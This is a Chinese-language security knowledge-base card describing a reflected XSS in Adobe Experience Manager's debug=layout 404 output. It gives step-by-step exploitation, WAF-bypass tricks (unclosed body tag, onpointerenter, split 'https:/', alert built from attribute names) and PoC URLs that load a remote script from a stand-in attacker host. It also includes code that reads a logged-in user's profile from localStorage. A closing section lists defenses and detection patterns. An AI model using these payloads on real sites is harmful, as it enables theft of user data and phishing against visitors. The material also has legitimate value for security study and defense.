---
id: web-generic-xss-aem-debug-layout-url-reflection
title: AEM ?debug=layout 调试模式把 404 路径原样嵌进布局调试 HTML：缺 > 的未闭合 body 标签借响应后续 > 闭合、onpointerenter 与属性拼 alert 绕 WAF 的反射型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: xss-aem-debug-layout-url-reflection-waf-bypass
tags:
- web
- xss
- reflected-xss
- aem
- adobe-experience-manager
- debug-mode
- waf-bypass
- url-reflection
- event-handler
- jquery
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:49:47+08:00'
  notes: 已对照原文与截图(12/13/14/16/19)核对：AEM ?debug=layout 输出布局调试文本、404 路径 <h1>Waldo</h1> 原样进入 res= 字段、<script> 被拦并实体编码、jQuery 2.0.3、onpointerenter+getScript 拆分 https://、缺 > 的 body 由响应后续 >(图13 为 type="sling:nonexisting">+<br>)闭合、alt=al lang=ert 属性拼 alert，均与原文一致；卡片未写目标品牌/域名/作者/来源URL，payload 已占位；未复现。
url: /docs/web/generic/xss/web-generic-xss-aem-debug-layout-url-reflection/
draft: false
kb_aliases:
- AEM debug=layout XSS
- Adobe Experience Manager 反射型 XSS
- CQ debug=layout URL 反射
- debug=layout 调试模式 XSS
- 缺 > 未闭合标签 XSS
---

## 一句话结论

Adobe Experience Manager（AEM/CQ）站点的 WCM Debug Filter 若在生产环境未关闭，页面 URL 加 `?debug=layout` 会输出组件布局调试信息；此时访问一个不存在的路径（404 页），请求路径会被原样插进调试输出的 `res=...` 字段成为 HTML（`/healthcare/<h1>Waldo</h1>?debug=layout` 的 `<h1>` 直接成为标签），构成 URL 路径反射型 XSS。目标 WAF（ModSecurity + AkamaiGHost）拦 `<script>`、常见事件与 `https://` 但放行 `<body>` 与 `onpointerenter`，可用 `jQuery.getScript('https:/'+'/attacker/x.js')` 加载外部脚本；WAF 再补「拦所有 HTML 标签」规则后，仍可用不带 `>` 的未闭合 `<body ...` 标签让规则失配，由响应自身后面的 `>` 把它闭合，并用属性变量 `top['al'+lang]` 拼出被拦的 `alert`。

## 原理

- **AEM 的 `?debug=layout`**：AEM（原 CQ）自带 Day CQ WCM Debug Filter，开启时任意页面加 `?debug=layout` 会输出页面所用组件的布局信息（形如 `res=/content/... sel=null type=cq:Page cell=homepage sp=homepage` 的逐行调试文本）。官方文档明确要求生产实例关闭该过滤器（性能与安全原因）。
- **404 路径反射进调试 HTML**：`debug=layout` 下访问不存在的路径（如 `/healthcare/<h1>Waldo</h1>?debug=layout`），返回的 404 调试页把请求路径拼进 `res=/content/.../<路径>.html` 的 `<span>` 调试文本中，未做 HTML 编码，`<h1>Waldo</h1>` 在响应源码里就是标签；而普通查询参数会被过滤/编码（如 `&lt;h1&gt;Hi+mom&lt;/h1&gt;`），所以注入点在这个「404 路径 + debug 布局输出」组合上。
- **WAF 规则缺口（手工探测）**：WhatWaf 识别为 ModSecurity（开源 WAF）与 AkamaiGHost；手工探测：拦 `<script>`、放行 `<body>`；拦 `onerror`/`onload`/`onmouseout` 等常用事件、放行冷门事件 `onpointerenter`；在路径中拦 `https://` 字符串。
- **绕 `https://` 并加载外部脚本**：页面已加载 jQuery，可用 `jQuery.getScript(url)` 以 GET 拉取远程 JS 并全局执行；被拦的 `https://` 在 JS 源码里拆成 `'https:/'+'/攻击者域名/路径'` 运行时拼接还原。整个 payload 塞进 `<body onpointerenter=...>`，鼠标移入即触发。
- **WAF 拦所有 HTML 标签后的缺 `>` 绕过**：WAF 的「HTML 标签」规则按完整标签（`<...>`）匹配，发送不带 `>` 的 `<body ...` 不命中；该字符串落入页面 HTML 后，响应模板后续自带的 `>`（截图里是 `type="sling:nonexisting">`，原文正文称来自 `<br>` 的 `>`）把它闭合成合法 `<body>` 标签，`.html sel="null" type="sling:nonexisting"` 等余下片段成了该标签的无害属性。
- **alert 被拦 → 属性名当变量拼出**：`<body alt=al lang=ert onmouseenter="top['al'+lang](...)"`——内联事件处理器作用域会把元素属性名当变量读取（`lang` 取到 `"ert"`），`top['al'+lang]` 即 `window['alert']`，源码不出现 `alert` 字面量。
- **窃取用户资料**：登录组件（原文为 Janrain）把用户资料写进浏览器 localStorage 的 `janrainCaptureProfileData`，注入脚本读该 key 即可拿走已登录用户的资料；也可用于钓鱼登录页、挂 BeEF 等。

## 触发条件

- 目标为 AEM/CQ 站点且 WCM Debug Filter 未在生产关闭：`?debug=layout` 可用；
- 访问不存在路径时，404 调试输出把请求路径原样嵌入 HTML（该版本/配置未编码）；
- WAF 为黑名单式（标签/事件/关键字特征匹配），且页面加载了 jQuery（用 getScript 变体时）；
- 受害者打开链接并触发交互事件（onpointerenter/onmouseenter 需鼠标移入）。

## 利用步骤

1. 识别 CMS：WhatCMS 或看首页源码（AEM 站点常见 Adobe DTM/广告前缀、clientlibs 痕迹）。
2. 试 `?debug=layout`：正常页面会输出 `res=/content/... sel=null type=cq:Page` 等布局调试行。
3. 验证反射：访问 `/xxx/<h1>Waldo</h1>?debug=layout`，看响应源码里 `<h1>` 是否原样出现在 `res=...` 字段中。
4. 摸 WAF 规则：`<script>` 被拦、`<body>` 放行；常用事件被拦、`onpointerenter` 放行；路径里 `https://` 被拦；确认页面有 jQuery（控制台 `jQuery.fn.jquery`）。
5. 第一版 payload（完整标签可用时）：`<body onpointerenter="jQuery.getScript('https:/'+'/attacker/x.js')">` 放在 URL 路径，末尾 `?debug=layout`，整体 URL 编码后发给受害者。
6. WAF 补「拦所有 HTML 标签」规则后：改用不带 `>` 的 `<body alt=al lang=ert onmouseenter="top['al'+lang](/x/)"?debug=layout`，由响应后续的 `>` 闭合标签。
7. 投递链接；脚本读 `localStorage.getItem('janrainCaptureProfileData')` 并外带。

## PoC

```text
# 1) 反射验证（看响应源码中 <h1> 未转义）
https://target/healthcare/<h1>Waldo</h1>?debug=layout

# 2) 首个可用 payload：onpointerenter + jQuery.getScript + 'https:/'+'/' 拼接
https://target/healthcare/%3Cbody%20onpointerenter=%22jQuery.getScript('https:/'+'/attacker.example/x.js')%22%3E?debug=layout

# 3) WAF 拦所有 HTML 标签后：无 > 的未闭合 body，由响应后续 > 闭合
https://target/healthcare/<body%20alt=al%20lang=ert%20onmouseenter="top['al'+lang](/x/)"?debug=layout
```

payload 3 在响应源码中的落点（示意）：

```html
res=/content/.../healthcare/<body alt="al" lang="ert" onmouseenter="top['al'+lang](/x/)" .html sel="null" type="sling:nonexisting"><br>
```

```js
// 窃取登录用户资料（localStorage）
var user = localStorage.getItem("janrainCaptureProfileData") || "Not logged in";
```

说明：截图所示的闭合 `>` 来自调试模板的 `type="sling:nonexisting">`，原文正文称来自 `<br>` 的 `>`；`top['al'+lang]` 依赖 `lang=ert` 属性变量（也可写 `top[alt+lang]`）。原文未发布完整 payload 文件，URL 与域名已占位化。

## 变体与关联

- 通用「URL 路径段原样回显 → 反射型 XSS」（非 AEM 场景，直接用 `<svg onload>`）：[[web-generic-xss-path-segment-reflected-svg]]
- 冷门事件绕事件黑名单（`onpointerenter` 与其它未收录事件）：[[web-generic-xss-waf-cold-event-comma-operator-truncation]]
- 属性名当变量拼 alert（`alt=al lang=ert`、`top[alt+lang]`）：[[web-generic-xss-runtime-function-name-construction-vectors]]
- 省略 `>` 的未闭合标签绕标签正则（EOF 解析）：[[web-generic-xss-tag-regex-html-tokenizer-bypass]]；本卡是它「由响应后续 `>` 闭合」的变体。
- jQuery `getScript` 作为外链脚本执行入口、字符串拼接绕关键字：[[web-generic-xss-js-no-function-name-object-keys-self-index-jquery-globaleval-getscript]]、[[web-generic-xss-js-global-object-bracket-property-comment-concat-bypass]]
- 变体：`top[alt+lang]` 与 `top['al'+lang]` 等价；`onpointerenter` 可换 WAF 未收录的其它事件；无 jQuery 时改用其它加载外部脚本的路径；事件换自动触发（如 `<details open ontoggle>`）时需另找入口。
- 影响：窃取 localStorage 中的用户资料、伪造登录页钓鱼、挂 BeEF hook。
- 边界：debug 关闭、Dispatcher 过滤拦住 `?debug=`、路径被 HTML 编码、WAF 改为解析器/白名单或补全上述规则时失效。

## 检测与防御

- 配置：生产环境在 AEM（OSGi/Dispatcher）关闭 WCM Debug Filter，禁止 `debug=layout`；按 Adobe 官方文档加固。
- 输出编码：404/调试输出中的请求路径必须做 HTML 编码，不原样拼入 HTML。
- WAF：不要依赖黑名单；对事件属性默认拒绝、按 HTML 解析器做白名单；能识别未闭合标签、`https:/` 拆分写法；对 `debug=layout` 直接拦截。
- 检测：URL 路径含 `%3C`/`<`、`onpointerenter`/`onmouseenter`、`top[`、`debug=layout` 的组合；404 页面返回大量布局调试文本。
- 缓解危害：CSP 禁止内联事件处理器与外部脚本；敏感用户资料不要长期存 localStorage。
